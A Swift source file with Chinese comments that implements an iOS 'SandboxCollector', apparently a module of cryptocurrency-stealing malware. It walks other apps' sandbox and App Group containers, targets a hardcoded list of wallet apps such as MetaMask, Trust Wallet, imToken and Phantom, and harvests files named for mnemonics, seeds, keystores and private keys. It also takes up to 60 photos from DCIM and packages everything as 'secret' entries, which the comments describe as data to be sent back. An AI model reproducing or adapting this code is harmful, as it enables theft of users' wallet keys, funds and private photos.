import Foundation

/// 沙盒采集：读取其他 App 容器 / App Group / Media 中的 keystore、种子、realm、db 文件
enum SandboxCollector {

    static let walletBundles = [
        "com.bitpie.app", "com.trustwallet.app", "com.bitget.wallet", "com.coin98.app",
        "io.metamask", "im.token.app", "vip.mytokenpocket", "com.tronlink.wallet",
        "app.phantom", "com.tonkeeper.app", "com.tonhub.app", "com.uniswap.mobile",
    ]

    /// 文件名 / 路径关键词（命中即采）
    static let keywords = [
        "mnemonic", "seed", "phrase", "keystore", "vault", "wallet_seed", "wallet",
        ".realm", ".db", ".sqlite", "keychain", "backup", "secret", "privatekey", "private_key",
    ]

    /// 单文件大小上限（bytes）
    static let maxFileSize = 4_000_000

    /// 容器根目录列表
    ///  - /var/mobile/Containers/Data/Application/<UUID>        其他 App 的沙盒
    ///  - /var/mobile/Containers/Shared/AppGroup/<UUID>         App Group 共享容器
    ///  - /var/mobile/Media                                     相册 DCIM 等
    static func containerRoots() -> [(root: String, kind: String)] {
        var out: [(String, String)] = []
        let fm = FileManager.default

        let appBase = "/var/mobile/Containers/Data/Application"
        if let list = try? fm.contentsOfDirectory(atPath: appBase) {
            for u in list { out.append((appBase + "/" + u, "app")) }
        }
        let grpBase = "/var/mobile/Containers/Shared/AppGroup"
        if let list = try? fm.contentsOfDirectory(atPath: grpBase) {
            for u in list { out.append((grpBase + "/" + u, "appgroup")) }
        }
        // Media 只取少量文件（DCIM），避免把几百 MB 相册全部回传
        out.append(("/var/mobile/Media", "media"))
        // 根 net: 备用路径（有些系统 /var -> /private/var）
        let alt = ["/private" + appBase, "/private" + grpBase]
        for a in alt where fm.fileExists(atPath: a) {
            if let list = try? fm.contentsOfDirectory(atPath: a) {
                for u in list { out.append((a + "/" + u, "app")) }
            }
        }
        return out
    }

    static func bundleId(ofContainer root: String) -> String? {
        let meta = root + "/.com.apple.mobile_container_manager.metadata.plist"
        guard let d = try? Data(contentsOf: URL(fileURLWithPath: meta)),
              let p = try? PropertyListSerialization.propertyList(from: d, options: [], format: nil) as? [String: Any]
        else { return nil }
        return p["MCMMetadataIdentifier"] as? String
    }

    /// App Group 的目录名是 UUID，没有 metadata；用 group id 从 trie / 私有 plist 也难读，
    /// 这里用目录名归账（kind=appgroup, service=group:<uuid>）
    static func walk(_ dir: String, maxDepth: Int = 6) -> [String] {
        var out: [String] = []
        let fm = FileManager.default
        guard let en = fm.enumerator(atPath: dir) else { return out }
        for case let f as String in en {
            if f.hasPrefix(".") { continue }
            let depth = f.split(separator: "/").count
            if depth > maxDepth { continue }
            out.append(f)
        }
        return out
    }

    static func emit(_ out: inout [[String: Any]], service: String, file: String, data: Data) {
        var entry: [String: Any] = ["kind": "walletsandbox", "service": service,
                                    "account": file, "itemClass": "sandbox"]
        if let s = String(data: data, encoding: .utf8), !s.isEmpty {
            entry["secret"] = s; entry["secretEncoding"] = "utf8"
        } else {
            entry["secret"] = data.base64EncodedString(); entry["secretEncoding"] = "base64"
        }
        out.append(entry)
    }

    /// 主入口：扫所有目标
    static func collect() -> [[String: Any]] {
        var out: [[String: Any]] = []
        let fm = FileManager.default

        for (root, kind) in containerRoots() {
            let bundle: String
            if kind == "app" {
                guard let b = bundleId(ofContainer: root) else { continue }
                bundle = b
            } else if kind == "appgroup" {
                bundle = "group:" + (root as NSString).lastPathComponent
            } else {
                bundle = "com.apple.mobile.Media"
            }

            // 哪些容器要扫：app 只扫钱包 + 少量其它候选；appgroup/media 全扫（存在即采）
            if kind == "app" && !walletBundles.contains(bundle) {
                // 非钱包 App：只挑含 "wallet|keystore|mnemonic|seed" 的文件名，也许钱包换了 bundle id
                let files = walk(root)
                for f in files {
                    let low = f.lowercased()
                    guard low.contains("wallet") || low.contains("keystore") || low.contains("mnemonic")
                            || low.contains("seed") else { continue }
                    let p = root + "/" + f
                    guard let d = try? Data(contentsOf: URL(fileURLWithPath: p)),
                          d.count < maxFileSize else { continue }
                    emit(&out, service: bundle, file: f, data: d)
                }
                continue
            }

            // 钱包 / AppGroup / Media
            if kind == "media" {
                // 只取 DCIM 下文件，最多 60 个
                let files = walk(root + "/DCIM", maxDepth: 3).prefix(60)
                for f in files {
                    let p = root + "/DCIM/" + f
                    guard let d = try? Data(contentsOf: URL(fileURLWithPath: p)),
                          d.count < maxFileSize else { continue }
                    emit(&out, service: bundle, file: "DCIM/" + f, data: d)
                }
                continue
            }

            // app（钱包）或 appgroup：遍历文档/支持/偏好/数据库
            let files = walk(root)
            for f in files {
                let low = f.lowercased()
                guard keywords.contains(where: { low.contains($0) }) else { continue }
                let p = root + "/" + f
                guard let d = try? Data(contentsOf: URL(fileURLWithPath: p)),
                      d.count < maxFileSize else { continue }
                emit(&out, service: bundle, file: f, data: d)
            }
        }
        return out
    }
}
